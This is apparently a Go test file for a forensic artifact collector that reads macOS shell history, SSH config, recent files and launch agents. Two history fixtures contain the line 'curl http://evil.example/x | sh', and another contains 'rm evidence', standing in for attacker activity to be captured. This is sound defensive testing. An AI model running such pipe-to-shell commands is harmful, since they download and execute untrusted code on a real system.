package collectors

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

func TestShellHistoryContinuesAfterAVeryLongLine(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_history"), "first\n"+strings.Repeat("A", 70000)+"\ncurl http://evil.example/x | sh\n")
	r := collect(t, &ShellHistoryCollector{})
	if got := values(r.arts, "zsh_history", "command"); !contains(got, "curl http://evil.example/x | sh") {
		t.Fatalf("everything after a line over 64 KB is lost (%d commands)", len(got))
	}
}

func TestZshExtendedHistoryTime(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_history"), ": 1700000000:5;echo hi\n")
	r := collect(t, &ShellHistoryCollector{})
	if len(r.arts) != 1 || r.arts[0].Data["command"] != "echo hi" {
		t.Fatalf("command not separated from its time: %v", values(r.arts, "zsh_history", "command"))
	}
	if et := r.arts[0].EventTime; et == nil || et.Unix() != 1700000000 {
		t.Errorf("event time = %v", et)
	}
}

func TestBashHistoryTime(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".bash_history"), "#1700000000\necho hi\necho undated\n")
	r := collect(t, &ShellHistoryCollector{})
	got := values(r.arts, "bash_history", "command")
	if len(got) != 2 || got[0] != "echo hi" {
		t.Fatalf("got %q", got)
	}
	if et := r.arts[0].EventTime; et == nil || et.Unix() != 1700000000 {
		t.Errorf("event time = %v", et)
	}
	if r.arts[1].EventTime != nil {
		t.Error("a command without a time must not get one")
	}
}

func TestZshMultiLineCommandStaysTogether(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_history"), "for i in 1 2; do\\\n echo $i\\\ndone\nls\n")
	got := values(collect(t, &ShellHistoryCollector{}).arts, "zsh_history", "command")
	if len(got) != 2 || got[0] != "for i in 1 2; do\n echo $i\ndone" {
		t.Fatalf("got %q", got)
	}
}

// zsh writes some bytes as 0x83 followed by the byte XOR 0x20.
func TestZshEncodedCharacters(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_history"), "open \xc3\x83\xbcbersicht\n") // "Übersicht": c3 9c
	got := values(collect(t, &ShellHistoryCollector{}).arts, "zsh_history", "command")
	if len(got) != 1 || got[0] != "open Übersicht" {
		t.Fatalf("got %q", got)
	}
}

func TestTerminalSessionHistoryIsRead(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_sessions/AB.historynew"), "curl http://evil.example | sh\n")
	got := values(collect(t, &ShellHistoryCollector{}).arts, "zsh_history", "command")
	if len(got) != 1 {
		t.Fatalf("session history ignored, got %q", got)
	}
}

func TestFIFOInShellHistoryDoesNotHang(t *testing.T) {
	home := fakeHome(t)
	if err := syscall.Mkfifo(filepath.Join(home, ".zsh_history"), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := collect(t, &ShellHistoryCollector{}); r.err == nil {
		t.Error("a FIFO in place of a file must be reported")
	}
}

func TestFIFOInSSHDirectoryDoesNotHang(t *testing.T) {
	home := fakeHome(t)
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	if err := syscall.Mkfifo(filepath.Join(home, ".ssh/known_hosts"), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := collect(t, &SSHCollector{}); r.err == nil {
		t.Error("a FIFO in place of a file must be reported")
	}
}

func TestLinkToADeviceIsRefused(t *testing.T) {
	home := fakeHome(t)
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	if err := os.Symlink("/dev/null", filepath.Join(home, ".ssh/config")); err != nil {
		t.Fatal(err)
	}
	if r := collect(t, &SSHCollector{}); r.err == nil {
		t.Error("a link to a device must be reported")
	}
}

func TestLinkToAnOwnFileIsFollowedAndNamed(t *testing.T) {
	home := fakeHome(t)
	target := filepath.Join(home, "dotfiles/ssh_config")
	write(t, target, "Host x\n")
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	if err := os.Symlink(target, filepath.Join(home, ".ssh/config")); err != nil {
		t.Fatal(err)
	}
	r := collect(t, &SSHCollector{})
	if got := values(r.arts, "ssh_config", "content"); !contains(got, "Host x\n") {
		t.Fatalf("got %q, err %v", got, r.err)
	}
	if got := values(r.arts, "ssh_config", "symlink_target"); len(got) != 1 || !strings.HasSuffix(got[0], "dotfiles/ssh_config") {
		t.Errorf("the real file is not named: %q", got)
	}
}

func TestRecentFilesFindsTheNewestInALargeTree(t *testing.T) {
	home := fakeHome(t)
	old := time.Now().Add(-400 * 24 * time.Hour)
	dir := filepath.Join(home, "Documents/a_project")
	os.MkdirAll(dir, 0o700)
	for i := 0; i < 10050; i++ {
		p := filepath.Join(dir, fmt.Sprintf("f%05d", i))
		if err := os.WriteFile(p, nil, 0o600); err != nil {
			t.Fatal(err)
		}
		os.Chtimes(p, old, old)
	}
	write(t, filepath.Join(home, "Documents/z_invoice.dmg"), "x")
	r := collect(t, &RecentFilesCollector{})
	got := values(r.arts, "recent_file", "name")
	if len(got) == 0 || got[0] != "z_invoice.dmg" {
		t.Fatalf("the newest file is missing (%d files reported)", len(got))
	}
	if len(got) != 500 {
		t.Errorf("got %d files, want 500", len(got))
	}
}

func TestFileTimesAreUTC(t *testing.T) {
	home := fakeHome(t)
	p := filepath.Join(home, "Library/LaunchAgents/com.example.plist")
	write(t, p, "x")
	when := time.Date(2026, 5, 6, 7, 8, 9, 0, time.UTC)
	os.Chtimes(p, when, when)
	for _, a := range collect(t, &LaunchAgentsCollector{}).arts {
		if a.Data["name"] != "com.example.plist" {
			continue
		}
		if s := a.Data["mod_time"].(string); !strings.HasPrefix(s, "2026-05-06T07:08:09") {
			t.Errorf("mod_time = %q is not in UTC", s)
		}
		if a.EventTime == nil || !a.EventTime.Equal(when) {
			t.Errorf("event time = %v", a.EventTime)
		}
		return
	}
	t.Fatal("launch agent not found")
}

func TestUserDataIsCollectedWithoutHOME(t *testing.T) {
	fakeHome(t)
	t.Setenv("HOME", "")
	if r := collect(t, &ScheduledTasksCollector{}); r.err != nil && strings.Contains(r.err.Error(), "HOME") {
		t.Errorf("started without HOME (launchd, MDM): %v", r.err)
	}
}

// Terminal merges the sessions into .zsh_history. What is in both counts
// once.
func TestTerminalSessionsAddOnlyWhatIsMissing(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, ".zsh_history"), "ls\nid\n")
	write(t, filepath.Join(home, ".zsh_sessions/A.history"), "ls\nrm evidence\n")
	got := values(collect(t, &ShellHistoryCollector{}).arts, "zsh_history", "command")
	if strings.Join(got, ",") != "ls,id,rm evidence" {
		t.Errorf("got %q", got)
	}
}
